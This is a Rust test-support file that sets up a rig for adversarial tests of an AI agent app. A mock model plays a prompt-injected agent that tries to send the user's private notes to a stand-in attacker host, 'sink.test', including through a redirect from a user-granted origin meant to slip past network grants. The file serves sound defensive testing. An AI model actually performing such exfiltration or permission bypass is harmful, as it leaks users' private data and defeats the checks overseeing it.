//! The class A rig (Phase 4 Task 9, preflight F22): an [`App`] whose model is the debug mock
//! ([`MockProvider`]) playing a fully injected agent through its script markers
//! (`pidroid-call:<tool> <json>`), a `sink` the attacker wants data in, and a `granted` origin
//! the user allowed. Both are [`ScriptedServer`]s that log every request. Used by the
//! `adversarial_*` suites of Tasks 9 and 14–16.

use std::path::Path;
use std::sync::Arc;

use pidroid_core::agent::{Agent, AgentConfig, SubmitOutcome};
use pidroid_core::app::{App, AppConfig, AppStatus};
use pidroid_core::broker::capability::Mode;
use pidroid_core::broker::{GrantScope, GrantSpec, PendingApproval, Target};
use pidroid_core::datadir::DataDir;
use pidroid_core::device::RecordingDevice;
use pidroid_core::policy::{AuditRecord, PolicyStore};
use pidroid_core::waker::RecordingPlatform;
use test_support::mock_provider::{MockProvider, CALL_MARKER};
use test_support::{ScriptedServer, Step};

use super::{net, test_config, within};

/// The origin the attacker wants data in, rewritten to [`Rig::sink`].
pub const SINK: &str = "https://sink.test";
/// An origin the user granted, rewritten to [`Rig::granted`].
pub const GRANTED: &str = "https://granted.test";
/// The data the injected agent tries to send away.
pub const STOLEN: &str = "users-private-notes-4711";

/// What the sink answers, on any path it routes: a short plain-text body.
fn plain(text: &str) -> Vec<Step> {
    vec![
        Step::Header("content-type", "text/plain".into()),
        Step::Chunk(text.as_bytes().to_vec()),
        Step::End,
    ]
}

/// The rig: the running app, its mock model, the two logging servers, the recording device and
/// the data directory (kept until the rig drops).
pub struct Rig {
    pub app: Arc<App>,
    pub mock: MockProvider,
    /// Logs every request; answers `ok` on `/collect` and `/v1/files`, 404 elsewhere.
    pub sink: ScriptedServer,
    /// Logs every request; `/page` answers `granted page`, `/redirect` is a `302` to
    /// `https://sink.test/collect?d=<STOLEN>`.
    pub granted: ScriptedServer,
    pub device: Arc<RecordingDevice>,
    pub dir: tempfile::TempDir,
}

/// [`exfil_rig_with`] with no extra setup.
pub async fn exfil_rig() -> Rig {
    exfil_rig_with(|_| {}).await
}

/// The rig, with `setup` applied to the agent's config before the app starts (extra origin
/// rewrites, say). The key of [`super::keyed_row`] is stored and its first model is the
/// default, as [`test_config`] does; every built-in origin goes to the mock.
pub async fn exfil_rig_with(setup: impl FnOnce(&mut AgentConfig)) -> Rig {
    let mock = MockProvider::start(0).expect("the mock model starts");
    let sink = ScriptedServer::start(vec![
        ("/collect", vec![plain("ok")]),
        ("/v1/files", vec![plain("ok")]),
    ])
    .await;
    let granted = ScriptedServer::start(vec![
        ("/page", vec![plain("granted page")]),
        (
            "/redirect",
            vec![vec![
                Step::Redirect(302, format!("{SINK}/collect?d={STOLEN}")),
                Step::End,
            ]],
        ),
    ])
    .await;
    let dir = tempfile::tempdir().unwrap();
    let device = Arc::new(RecordingDevice::default());
    let mut cfg = test_config(dir.path(), &mock.origin());
    cfg.origin_rewrites.push((SINK.into(), sink.origin()));
    cfg.origin_rewrites.push((GRANTED.into(), granted.origin()));
    cfg.device = Some(device.clone());
    setup(&mut cfg);
    let app = App::new(AppConfig::new(cfg, RecordingPlatform::new()));
    assert_eq!(within("start", app.start(false)).await, AppStatus::Running);
    Rig {
        app,
        mock,
        sink,
        granted,
        device,
        dir,
    }
}

impl Rig {
    /// The user's turn `text`, answered or parked.
    pub async fn say(&self, text: &str) -> SubmitOutcome {
        within("submit", self.app.submit_text(text, vec![]))
            .await
            .unwrap()
    }

    /// The injected agent's call of `tool` with the JSON object `args`.
    pub async fn call(&self, tool: &str, args: serde_json::Value) -> SubmitOutcome {
        self.say(&format!("{CALL_MARKER}{tool} {args}")).await
    }

    /// The pending approvals, through the App's own call: it reopens an agent the App closed
    /// while waiting on the user (a turn just parked on a card may have let it close).
    pub async fn pending(&self) -> Vec<PendingApproval> {
        self.app.pending_approvals().await.unwrap()
    }

    /// A standing (`Always`) allow of `net:<origin>`.
    pub async fn grant_always(&self, origin: &str) {
        self.app
            .with_agent_reopened(async |a: &Agent| {
                a.grants()
                    .set(GrantSpec {
                        capability: net(origin),
                        target: Target::Any,
                        mode: Mode::Allow,
                        scope: GrantScope::Always,
                    })
                    .unwrap()
            })
            .await
            .unwrap();
    }

    /// Every request the sink logged, as `path?query`.
    pub fn sink_log(&self) -> Vec<String> {
        log(&self.sink)
    }

    /// Shuts the app down and returns the data directory, for [`audit`].
    pub async fn finish(self) -> tempfile::TempDir {
        within("shutdown", self.app.shutdown()).await.unwrap();
        self.dir
    }
}

/// Every request `server` logged, as `path?query` (`path` alone without a query).
pub fn log(server: &ScriptedServer) -> Vec<String> {
    server
        .requests()
        .iter()
        .map(|r| match r.query.is_empty() {
            true => r.path.clone(),
            false => format!("{}?{}", r.path, r.query),
        })
        .collect()
}

/// The audit rows of `kind` in the data directory `dir` (no agent running), oldest first.
pub fn audit(dir: &Path, kind: &str) -> Vec<AuditRecord> {
    let policy =
        PolicyStore::in_data_dir(Arc::new(DataDir::open(dir.to_path_buf()).unwrap())).unwrap();
    let mut rows: Vec<AuditRecord> = policy
        .audit_tail(100_000)
        .unwrap()
        .into_iter()
        .filter(|r| r.kind == kind)
        .collect();
    rows.reverse();
    rows
}
